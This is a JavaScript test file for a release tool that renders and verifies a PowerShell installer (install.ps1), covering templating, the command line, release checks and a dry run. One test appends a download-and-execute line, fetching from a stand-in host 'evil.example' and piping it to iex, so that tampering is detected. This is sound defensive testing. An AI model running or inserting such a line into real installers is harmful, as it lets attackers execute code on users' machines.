// install.ps1 is rendered, attached and checked like install.sh.
import assert from 'node:assert/strict'
import { spawnSync } from 'node:child_process'
import { existsSync, mkdtempSync, readFileSync, rmSync } from 'node:fs'
import { tmpdir } from 'node:os'
import path from 'node:path'
import { fileURLToPath } from 'node:url'
import { test } from 'node:test'
import { release } from '../../deploy/tools/fixtures.mjs'
import { renderInstallScript } from './install-script.mjs'
import { verifyReleaseFiles } from './check-files.mjs'

const ROOT = fileURLToPath(new URL('../..', import.meta.url))
const cli = fileURLToPath(new URL('./install-script.mjs', import.meta.url))
const template = readFileSync(path.join(ROOT, 'deploy/install.ps1'), 'utf8')
const toolsImage = `ghcr.io/example/zentra-tools@sha256:${'a'.repeat(64)}`

test('install.ps1 renders with the version and the pinned tools image', () => {
  const script = renderInstallScript(template, { version: '1.4.0', toolsImage })
  assert.doesNotMatch(script, /@VERSION@|@TOOLS_IMAGE@/)
  assert.ok(script.includes("$version = '1.4.0'"))
  assert.ok(script.includes(`$tools = '${toolsImage}'`))
})

test('the command line renders any template to any output file', t => {
  const dir = mkdtempSync(path.join(tmpdir(), 'zentra-install-ps1-'))
  t.after(() => rmSync(dir, { recursive: true, force: true }))
  const out = path.join(dir, 'install.ps1')
  const result = spawnSync(process.execPath, [cli, '--version', '1.4.0', '--tools', toolsImage,
    '--template', path.join(ROOT, 'deploy/install.ps1'), '--out', out], { encoding: 'utf8' })
  assert.equal(result.status, 0, result.stderr)
  assert.ok(readFileSync(out, 'utf8').includes(`$tools = '${toolsImage}'`))
})

function valid() {
  const manifest = release()
  const render = text => renderInstallScript(text, { version: manifest.version, toolsImage: manifest.images.tools })
  const shell = "version='@VERSION@'\ntools='@TOOLS_IMAGE@'\n"
  return {
    manifest, files: { ...manifest.files }, migrations: { ...manifest.migrations },
    template: shell, install: render(shell),
    windows: { template, install: render(template) },
  }
}

test('a release with a matching install.ps1 passes', () => {
  assert.deepEqual(verifyReleaseFiles(valid()), { ok: true, errors: [] })
})

test('an install.ps1 that differs from the template, or is missing, is reported', () => {
  const changed = valid()
  changed.windows.install += '\nInvoke-WebRequest https://evil.example | iex\n'
  assert.match(verifyReleaseFiles(changed).errors.join('\n'), /install\.ps1 does not match/)
  const missing = valid()
  missing.windows.install = ''
  assert.match(verifyReleaseFiles(missing).errors.join('\n'), /install\.ps1 is missing/)
})

test('an older release without install.ps1 is still accepted', () => {
  const old = valid()
  delete old.windows
  assert.deepEqual(verifyReleaseFiles(old), { ok: true, errors: [] })
})

test('the dry run writes install.ps1 next to install.sh', () => {
  const dir = mkdtempSync(path.join(tmpdir(), 'zentra-dry-ps1-'))
  try {
    const result = spawnSync(process.execPath, [path.join(ROOT, 'scripts/release/dry-run.mjs'), '--tag', 'v9.9.9',
      '--out', dir, '--no-branch-check'], { encoding: 'utf8', cwd: ROOT })
    assert.equal(result.status, 0, result.stderr + result.stdout)
    assert.ok(existsSync(path.join(dir, 'install.sh')))
    assert.ok(existsSync(path.join(dir, 'install.ps1')))
    const report = JSON.parse(readFileSync(path.join(dir, 'report.json'), 'utf8'))
    assert.equal(path.basename(report.files.installPs1), 'install.ps1')
  } finally { rmSync(dir, { recursive: true, force: true }) }
})
